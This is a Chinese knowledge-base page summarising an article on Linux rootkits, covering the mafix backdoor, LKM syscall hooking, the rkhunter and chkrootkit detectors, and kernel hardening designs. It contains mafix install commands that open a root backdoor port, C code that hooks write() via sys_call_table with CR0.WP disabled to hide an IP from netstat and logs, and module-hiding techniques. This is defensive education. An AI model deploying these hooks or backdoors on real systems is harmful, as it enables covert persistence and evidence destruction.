---
title: Linux RootKit 核心技术原理、检测工具与内核防护方案
description: 系统梳理 Linux RootKit 核心技术原理：应用级 RootKit（以 mafix 为例替换系统二进制）、内核级 LKM RootKit
  劫持系统调用（以 write() 为例隐藏网络连接/日志）、检测工具 rkhunter 与 chkrootkit 原理对比，以及两种内核防护方案：单模块内核与带安全检测的
  LKM 监控机制（拦截 create_module、记录系统调用地址变化、隐藏检测器自身）。
category: program-analysis
tags:
- Linux RootKit
- LKM
- System Call Hooking
- rkhunter
- chkrootkit
- Kernel Hardening
- Rootkit Detection
- Kernel Module Monitoring
date: 2024-01-15
updated: '2026-11-20'
---

## 概述

本页面基于 0w1Club 归档文章《对于RootKit的一次假想渗透及防护》整理，系统梳理 Linux RootKit 的核心技术分类、典型实现原理、主流检测工具工作机制，以及两种内核级防护架构设计。文章以「小黑入侵、小白防守」的攻防故事为载体，涵盖从应用级替换系统二进制、内核级劫持系统调用，到检测工具原理对比、单模块内核与 LKM 监控机制两种加固方案的完整技术链路。

> **归档来源**：0w1Club 微信公众号文章《对于RootKit的一次假想渗透及防护》
> **适用场景**：Linux 系统安全加固、RootKit 应急响应排查、内核安全机制研究、红蓝对抗技术储备

---

## RootKit 技术分类与演进

RootKit 按作用层级分为三类，演进路径体现了攻击者对系统权限控制深度的不断深入：

| 层级 | 典型代表 | 核心手段 | 特点 |
|------|----------|----------|------|
| **应用级** | mafix、t0rn | 替换 `login`、`ps`、`ls`、`netstat` 等系统工具；修改 `.rhosts` 等配置文件 | 实现简单，但易被文件完整性校验（如 `rpm -V`、`debsums`、`AIDE`、`Tripwire`）发现 |
| **内核级 (LKM)** | enyelkm、Adore | 通过可装载内核模块劫持系统调用（`sys_call_table`）、修改内核数据结构 | 隐蔽性强，可隐藏进程、端口、文件、网络连接、日志记录；需 Root 权限加载模块 |
| **硬件级** | BIOS/UEFI RootKit | 感染固件、引导扇区、虚拟化层（BluePill 类） | 在 OS 加载前获得控制权，极难清除，属高级持久化威胁 (APT) 范畴 |

> **关联背景**：内核级 LKM RootKit 是当前主流威胁形态，利用 Linux 模块机制动态扩展内核功能，本质是 **合法机制的恶意利用**。防御核心在于 **管控模块加载** 与 **监控关键内核数据结构完整性**。

---

## 应用级 RootKit 实战剖析：mafix

### 功能定位
- **类型**：轻量级应用级 RootKit
- **核心机制**：伪造 SSH 协议漏洞，批量替换系统关键二进制（`login`、`ps`、`ls`、`netstat` 等），植入后门验证逻辑
- **特征**：配置简单、可自定义密码与端口、提供日志清理工具（`wtmp`/`utmp`/`lastlog`）

### 安装与使用流程（文章实录）

```bash
# 解压
tar -zxvf mafix.tar.gz

# 安装格式：.root <密码> <端口>
./root mypass 12345

# 防火墙放行端口
iptables -A INPUT -p tcp --dport 12345 -j ACCEPT

# 攻击机连接
ssh 192.168.10.30 -p 12345
# 登录后直接获得 root 权限
```

### 核心代码逻辑分析

1. **批量替换系统命令**  
   遍历预设命令列表，将原始二进制备份（通常重命名为 `.cmd.bak`），写入植入后门逻辑的替代品。

2. **密码存储与保护**  
   - 密码经 **MD5** 加密后存入 `/etc/sh.conf`
   - 对配置文件执行 `chattr +i` 写保护，防止被篡改或删除

3. **后门验证流程**  
   替换后的 `login`/`sshd` 在认证阶段拦截输入，与 `/etc/sh.conf` 中的 MD5 值比对，匹配直接授予 Root 会话。

> **防御启示**：应用级 RootKit 本质是 **文件完整性破坏**。部署 `AIDE`、`Tripwire`、`rpm -Va`/`debsums -c` 定期巡检关键二进制哈希值，可高概率发现此类替换。

---

## 内核级 LKM RootKit 核心技术：系统调用劫持

### 原理基础：LKM 与系统调用表

- **LKM (Loadable Kernel Modules)**：Linux 支持运行时动态加载/卸载内核模块，合法用于驱动、文件系统扩展。
- **系统调用入口**：用户态通过 `syscall`/`int 0x80`/`sysenter` 陷入内核，内核通过 `sys_call_table` (系统调用表) 分发到具体处理函数。
- **劫持点**：LKM 加载后可修改 `sys_call_table` 中目标系统调用的函数指针，指向自定义的 `new_xxx()`，实现 **参数过滤、返回值篡改、调用链隐藏**。

### 经典案例：劫持 `write()` 隐藏网络连接与日志

#### 攻击目标
- 隐藏特定 IP（如 `192.168.0.42`）的 `netstat -at` 输出
- 同步抹除 `/var/log/` 登录记录中该 IP 的痕迹

#### 关键代码逻辑（文章实录）

```c
// 原始 write 系统调用指针保存
asmlinkage long (*orig_write)(unsigned int fd, const char __user *buf, size_t count);

// 替代实现
asmlinkage long new_write(unsigned int fd, const char __user *buf, size_t count) {
    char kbuf[256];
    // 从用户态拷贝数据到内核缓冲区判断
    if (copy_from_user(kbuf, buf, min(count, sizeof(kbuf)-1)) == 0) {
        kbuf[min(count, sizeof(kbuf)-1)] = '\0';
        // 若包含目标 IP 字符串，直接返回 count（假装写入成功），实则丢弃
        if (strstr(kbuf, "192.168.0.42") != NULL) {
            return count;
        }
    }
    // 否则调用真实 write
    return orig_write(fd, buf, count);
}

// 模块初始化：替换 sys_call_table[__NR_write]
static int __init lkm_init(void) {
    orig_write = sys_call_table[__NR_write];
    write_cr0(read_cr0() & ~0x10000);  // 关闭 WP 位 (CR0.WP)
    sys_call_table[__NR_write] = new_write;
    write_cr0(read_cr0() | 0x10000);   // 恢复 WP 位
    return 0;
}
```

#### 效果演示
| 场景 | 加载 LKM 前 | 加载 LKM 后 |
|------|-------------|-------------|
| `netstat -at` | 显示 `192.168.0.42` 的 telnet 连接 | **该行消失**，连接被隐藏 |
| `/var/log/secure` 登录记录 | 含 `192.168.0.42` 条目 | **该行消失**，日志被净化 |

> **技术要点**：
> - 仅劫持 **关键系统调用**（`write`、`getdents64`、`read`、`kill`、`fork`、`clone`、`execve`、`getuid`、`query_module` 等）即可实现全方位隐藏
> - 需关闭 CPU **WP (Write Protect) 位** 修改只读页表中的 `sys_call_table`，现代内核已将其设为只读，需额外绕过 (如 `kallsyms_lookup_name` 获取地址、修改页表属性、使用 `ftrace`/`kprobes` 等替代方案)

### 关联技术生态

- [[linux-kernel-hardening-mechanisms]]：Linux 内核编译期硬化、内存保护、控制流完整性 (CFI)、硬件辅助防护等系统性缓解措施
- [[process-injection-tampering-techniques]]：进程镂空/篡改技术对比（Windows 视角），理解跨平台内存注入与系统调用劫持的共性
- [[memory-scanning-tools-evasion-techniques]]：内存扫描工具 (Hunt-Sleeping-Beacons、BeaconHunter、patriot、moneta、pe-sieve、MalMemDetect) 检测原理与 UDRL 规避实现，关联 LKM 隐藏模块对抗内存取证

---

## 主流检测工具原理对比：rkhunter vs chkrootkit

### rkhunter (Rootkit Hunter)

#### 核心机制
- **特征库匹配**：维护已知 RootKit 文件特征、异常权限、可疑内核模块的数据库
- **多维度检测**：
  - 关键二进制文件哈希对比 (对应应用级 RootKit 替换)
  - 文件权限异常扫描 (SUID/SGID、world-writable)
  - 内核模块枚举 (`/proc/modules`、`lsmod`) 与特征比对
  - 网络接口混杂模式检测
  - 启动脚本、计划任务、环境变量异常排查
- **数据库更新**：`rkhunter --update` 在线同步最新特征库

#### 典型使用流程
```bash
# 自动化安装
./installer.sh --install

# 全量检查
rkhunter --checkall

# 查看日志
cat /var/log/rkhunter/rkhunter.log
```

#### 优势与局限
| 维度 | 说明 |
|------|------|
| 优势 | 检测面广、特征库维护活跃、输出结构化报表、支持定时任务自动化巡检 |
| 局限 | **仅能查已知特征**；内核级 LKM 若隐藏模块自身、Hook `readdir`/`read` 可绕过文件系统层面枚举；依赖用户态工具链完整性 |

---

### chkrootkit

#### 核心机制
- **行为启发式检测**：不完全依赖特征库，而是检测 **异常行为痕迹**
- **检测项目**：
  - 系统命令被替换 (对比 `strings`、`last`、`login`、`ps`、`netstat` 等二进制特征字符串)
  - `utmp`/`wtmp`/`lastlog` 日志被篡改
  - 网卡混杂模式
  - **恶意内核模块** (遍历 `/proc/modules`、检查模块名、符号表异常)
  - 可疑进程隐藏 (`ps` 与 `/proc` 目录对比)

#### 关键源码片段分析（文章实录）

```c
// 1. 取消别名，防止别名命令干扰检测结果
system("unalias -a");

// 2. 定义需检查的命令与工具路径，用户可自行扩展
char *cmds[] = {"ls", "ps", "netstat", "login", "top", ...};

// 3. 核心检测逻辑：对比命令输出与 /proc 实际状态
//    例如 ps 输出的 PID 列表 vs /proc/<pid> 目录是否存在
```

#### 优势与局限
| 维度 | 说明 |
|------|------|
| 优势 | 轻量、无需安装、启发式能力强、对未知变种有一定发现能力 |
| 局限 | 误报率较高、深度内核 Hook (如劫持 `getdents64` 隐藏 `/proc` 目录) 可绕过、依赖基础工具链未被污染 |

---

### 两工具互补策略

| 场景 | 推荐组合 |
|------|----------|
| 例行巡检 | `rkhunter --checkall` (全量特征库) + `chkrootkit` (行为启发式) |
| 应急响应 | 结合 **离线只读介质** (Live CD/USB) 启动，挂载受害磁盘扫描，规避内存驻留 RootKit 对检测工具的 Hook |
| 深度排查 | 引入 **内核完整性度量** (IMA/EVM)、**eBPF 运行时监控** (bpftrace、Tetragon)、**硬件信任锚** (TPM PCR 度量) |

> **关联实践**：[[src-asset-collection-vulnerability-hunting-workflow]] 中的持续化资产监控与指纹识别体系，可扩展至主机级 RootKit 周期性巡检流水线。

---

## 内核级防护方案：两种架构设计

文章提出两种针对 LKM RootKit 的内核防护架构，分别适用于 **不扩展场景** 与 **研发扩展场景**。

### 方案一：单模块内核

#### 核心思想
> 系统启动后 **彻底禁止加载任何内核模块**，从根源切断 LKM RootKit 注入路径。

#### 实现方式
- 内核编译时 **不启用 `CONFIG_MODULES`** (即 `CONFIG_MODULES=n`)，或运行时通过 `kernel.modules_disabled=1` (sysctl) 永久锁定模块加载接口
- 等效于将 `create_module()` / `init_module()` / `finit_module()` 系统调用置为空实现

#### 适用场景
- 生产环境固化部署、嵌入式设备、合规要求严格的关键基础设施
- **不适用**：需要动态加载驱动、文件系统、调试模块的开发/测试/科研环境

#### 关联硬化
- [[linux-kernel-hardening-mechanisms]] 中的 **编译期硬化** 章节：`CONFIG_MODULES=n`、`CONFIG_MODULE_SIG_FORCE=y`、`CONFIG_SECURITY_LOCKDOWN_LSM=y` 等配置项

---

### 方案二：带安全检测的 LKM 监控机制

#### 核心思想
> 允许合法模块加载，但由 **先行加载的可信监控模块 (LKM Detector)** 全程管控、审计、告警后续所有模块活动。

#### 三大核心子机制

##### 模块加载拦截与审计 (`create_module` Hook)
- **拦截点**：`create_module()` 系统调用 (老内核) 或 `init_module()`/`finit_module()` (新内核)
- **审计动作**：记录模块名称、时间戳、调用进程 PID/UID、调用栈到隐藏日志文件 `/root/log_lkm`
- **关键代码** (文章实录)：

```c
asmlinkage long new_create_module(const char __user *name_user, size_t size) {
    char kname[MODULE_NAME_LEN];
    if (copy_from_user(kname, name_user, MODULE_NAME_LEN-1) == 0) {
        kname[MODULE_NAME_LEN-1] = '\0';
        // 记录到隐藏日志，而非 /proc/kmsg (防攻击者篡改)
        log_to_hidden_file("/root/log_lkm", kname);
    }
    return orig_create_module(name_user, size);
}
```

> **设计亮点**：日志写入 **隐藏文件** 而非 `/proc/kmsg`，规避攻击者通过读取内核日志发现并清理自身痕迹。

##### 系统调用表地址完整性校验
- **基线建立**：监控模块加载早期 (系统启动完成、业务模块加载前) 遍历 `sys_call_table`，记录前 240 个 (或关键子集) 系统调用地址到 `/root/log_lkm`
- **周期性/触发式对比**：后续定期或收到告警时，再次遍历 `sys_call_table` 记录到 `/root/log_syscall`，两文件对比
- **关键监控调用集** (文章列举)：
  `getdents64`、`kill`、`read`、`write`、`fork`、`clone`、`execve`、`getuid`、`query_module`
- **关键代码** (文章实录)：

```c
static int __init syscall_audit_init(void) {
    struct file *f = filp_open("/root/log_lkm", O_WRONLY|O_CREAT|O_APPEND, 0600);
    for (int i = 0; i < NR_SYSCALLS; i++) {
        char buf[64];
        snprintf(buf, sizeof(buf), "syscall[%d]=%p\n", i, sys_call_table[i]);
        kernel_write(f, buf, strlen(buf), &f->f_pos);
    }
    filp_close(f, NULL);
    return 0;
}
```

##### 检测器自身隐藏 (反取证)
- **模块隐藏**：从 `list_head modules` 链表中 `list_del(&this->list)`，同时从 `kset`/`module_kset` 移除，使 `lsmod`、`/proc/modules` 不可见
- **文件隐藏**：Hook `getdents64` 过滤 `/root/log_lkm`、`/root/log_syscall` 目录项
- **持久化加载**：在 `/etc/rc.local` 或 `systemd` 服务中 `insmod detector.ko`，保证重启后自动驻留

#### 适用场景
- 需保留动态模块加载能力的开发测试环境、科研平台、插件化业务系统
- 配合 **内核模块签名强制验证** (`CONFIG_MODULE_SIG_FORCE=y`)、**IMA/EVM 度量** 形成纵深防御

#### 关联生态
- [[linux-kernel-hardening-mechanisms]]：模块签名、Lockdown LSM、IMA/EVM、Kernel Page Table Isolation (KPTI)
- [[memory-scanning-tools-evasion-techniques]]：内存扫描工具对隐藏模块的检测能力 (遍历 `modules` 链表 vs 扫描物理内存查找 `module` 结构体特征)

---

## 综合防御体系建议

| 防御层级 | 措施 | 对抗目标 |
|----------|------|----------|
| **编译/部署期** | `CONFIG_MODULES=n` 或 `kernel.modules_disabled=1`；启用 `MODULE_SIG_FORCE`、`LOCKDOWN_LSM`、`IMA/EVM`、`KPTI`、`CET`、`SHADOW_STACK` | 切断/加固 LKM 注入路径，提升内核代码完整性门槛 |
| **运行时监控** | 部署 eBPF 程序监控 `init_module`/`finit_module`/`delete_module` 系统调用；监控 `sys_call_table`/`IDT`/`GDT`/`MSR` 关键结构完整性；Tetragon/Falco/Tracee 等运行时安全引擎 | 实时发现模块加载、系统调用劫持、内核数据结构篡改 |
| **文件完整性** | AIDE/Tripwire 离线数据库巡检 `/bin`、`/sbin`、`/lib/modules`、`/boot` 关键路径 | 发现应用级二进制替换、内核模块文件落地 |
| **内存取证** | 定期/触发式 `LiME`/`AVML` 采集内存镜像；`volatility3`/`linux_memory_analysis` 分析隐藏模块、Hook 痕迹 | 绕过 RootKit Hook 发现驻留内核恶意代码 |
| **硬件信任锚** | TPM PCR 度量启动链 (BIOS/UEFI → Bootloader → Kernel → Initrd → LKM)；远程认证 | 确保从掉电到运行的完信任链，防范 Bootkit/UEFI RootKit |
| **最小权限与审计** | 禁止直接 Root 登录、强制 `sudo` 审计、命令审计 (`auditd`、`sysdig`)、`/var/log` 仅追加不可删 | 限制攻击者获取 Root 后植入 LKM 的操作窗口 |

---

## 总结与展望

| 技术演进 | 攻击侧关键突破 | 防守侧核心对策 |
|----------|----------------|----------------|
| 应用级 RootKit | 替换系统二进制、污染工具链 | 文件完整性校验 (AIDE/Tripwire)、只读根文件系统、容器化不可变基础设施 |
| 内核级 LKM RootKit | 劫持 `sys_call_table`、隐藏模块/文件/进程/网络 | 禁用/签名/审计模块加载、eBPF 运行时完整性监控、硬件信任锚度量启动链 |
| 硬件/固件级 RootKit | 感染 BIOS/UEFI/Option ROM、虚拟化层逃逸 | TPM Measured Boot、Intel Boot Guard/AMD SKINIT、硬件写保护 SPI Flash、外部验证器 |

> **核心认知**：RootKit 本质是 **利用合法扩展机制实现越权持久化**。防御的根本不在于「查杀已知样本」，而在于 **管控扩展机制的准入、运行时行为审计、关键数据结构完整性度量**，并构建 **从硬件信任锚到应用层的完整信任链**。

---

## 交叉引用索引

- [[linux-kernel-hardening-mechanisms]] — Linux 内核编译期/运行期硬化配置清单
- [[memory-scanning-tools-evasion-techniques]] — 内存扫描工具与 UDRL 规避技术对抗矩阵
- [[process-injection-tampering-techniques]] — 进程镂空/篡改技术跨平台对比 (含 Linux `ptrace`/`process_vm_writev` 注入)
- [[src-asset-collection-vulnerability-hunting-workflow]] — 资产持续监控与指纹识别体系，可扩展至主机级 RootKit 巡检流水线
- [[redteam-hw-opsec-guidelines]] — 红队演练 OPSEC 规范，含工具指纹清洗、C2 隐匿、日志反取证，理解攻击视角下的 RootKit 部署考量

---

## 附录：文章关键代码片段速查表

| 片段 | 功能 | 关键 API/技巧 |
|------|------|---------------|
| `mafix` 密码存储 | MD5 加密 + `chattr +i` 写保护 | `md5sum`、`chattr` |
| `write()` Hook | 过滤含特定 IP 的输出 | `copy_from_user`、`strstr`、CR0.WP 位翻转 |
| `create_module()` Hook | 记录模块名到隐藏日志 | `copy_from_user`、`kernel_write` 隐藏文件 |
| 系统调用地址基线采集 | 遍历 `sys_call_table` 记录地址 | `filp_open`/`kernel_write`/`filp_close` 内核态文件操作 |
| 检测器模块隐藏 | `list_del` 从 `modules` 链表移除 | `module_hide()` 常见实现模式 |

---

*页面维护者：数字知识库策展人*  
*最后更新：2024-01-15*  
*数据源：0w1Club 微信归档文章《对于RootKit的一次假想渗透及防护》*

## 来源

- [360安全应急响应中心-201408-202303_301](../sources/360安全应急响应中心-201408-202303_301.md)
